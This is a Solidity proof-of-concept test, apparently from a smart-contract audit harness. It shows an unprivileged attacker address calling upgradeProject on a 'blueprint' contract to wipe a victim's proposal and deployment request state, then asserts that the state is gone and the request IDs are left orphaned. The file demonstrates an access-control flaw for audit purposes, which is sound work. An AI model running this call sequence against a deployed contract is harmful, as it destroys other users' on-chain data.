// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_284_L03_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    bytes32 constant PID_PROPOSAL = bytes32(uint256(0x1111));
    bytes32 constant PID_DEPLOY = bytes32(uint256(0x2222));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);

        bytes32 propReq = _createProposal();
        bytes32 depReq = _createDeployment();

        // Sanity: state was set by the victim.
        (, bytes32 beforeProp, ) = blueprint.getProjectInfo(PID_PROPOSAL);
        assertEq(beforeProp, propReq, "proposal not set");
        (, , bytes32[] memory beforeDeps) = blueprint.getProjectInfo(PID_DEPLOY);
        assertEq(beforeDeps.length, 1, "deployment not set");

        // Attacker (unprivileged) wipes both projects' request state.
        _attackUpgrade(PID_PROPOSAL, "anyoneCanUpgradeProjectProposal");
        _attackUpgrade(PID_DEPLOY, "anyoneCanUpgradeProjectDeployment");

        // State is wiped.
        (, bytes32 afterProp, ) = blueprint.getProjectInfo(PID_PROPOSAL);
        assertEq(afterProp, bytes32(0), "proposal not wiped");
        (, , bytes32[] memory afterDeps) = blueprint.getProjectInfo(PID_DEPLOY);
        assertEq(afterDeps.length, 0, "deployment not wiped");

        // Latest request IDs remain stale/orphaned, no longer resolvable via project.
        assertEq(blueprint.getLatestProposalRequestID(VICTIM), propReq, "latest proposal changed");
        assertEq(blueprint.getLatestDeploymentRequestID(VICTIM), depReq, "latest deployment changed");
    }

    function _createProposal() private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createProjectIDAndProposalRequest(
            PID_PROPOSAL, "base64RecParam", "https://server.example"
        );
    }

    function _createDeployment() private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createProjectIDAndDeploymentRequest(
            PID_DEPLOY, "base64Proposal", "https://server.example"
        );
    }

    function _attackUpgrade(bytes32 pid, string memory label) private {
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass(label, address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
